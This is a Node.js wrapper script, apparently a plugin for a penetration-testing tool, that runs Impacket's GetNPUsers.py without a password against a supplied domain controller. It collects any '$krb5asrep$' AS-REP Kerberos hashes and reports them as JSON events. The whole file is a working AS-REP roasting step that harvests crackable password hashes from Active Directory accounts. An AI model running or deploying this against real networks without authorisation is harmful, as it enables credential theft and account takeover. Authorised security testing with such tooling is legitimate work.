import { spawn } from "node:child_process";

let input = "";
process.stdin.setEncoding("utf8");
process.stdin.on("data", (chunk) => (input += chunk));
process.stdin.on("end", () => {
  const request = JSON.parse(input || "{}");
  const emit = (event) => process.stdout.write(`${JSON.stringify(event)}\n`);
  const target = String(request.target ?? "");
  const domain = String(request.options?.domain ?? "WORKGROUP");
  const user = String(request.options?.user ?? "guest");
  const child = spawn("GetNPUsers.py", [`${domain}/${user}`, "-no-pass", "-dc-ip", target], { stdio: ["ignore", "pipe", "pipe"] });
  let stdout = "";
  let stderr = "";
  child.stdout.on("data", (chunk) => (stdout += chunk));
  child.stderr.on("data", (chunk) => (stderr += chunk));
  child.on("error", (error) => {
    emit({ type: "error", message: `Impacket failed: ${error.message}` });
    process.exitCode = 1;
  });
  child.on("close", (code) => {
    const plain = stdout.replace(/\x1b\[[0-9;]*m/g, "");
    const hashes = [];
    for (const line of plain.split("\n")) {
      const trimmed = line.trim();
      if (!trimmed) continue;
      if (trimmed.includes("$krb5asrep$")) hashes.push(trimmed);
    }
    if (code !== 0 && !hashes.length && !plain.trim()) {
      emit({ type: "error", message: `Impacket failed: ${stderr.trim() || `exited with ${code}`}` });
      process.exitCode = 1;
      return;
    }
    emit({
      type: "result",
      summary: hashes.length ? `Impacket got ${hashes.length} AS-REP hashes from ${target}.` : `Impacket got no AS-REP hashes from ${target}.`,
      data: { target, domain, user, hashes: hashes.slice(0, 100) },
    });
    emit({ type: "done", summary: hashes.length ? `Impacket finished: ${hashes.length} hashes.` : "Impacket finished: no hashes." });
  });
});
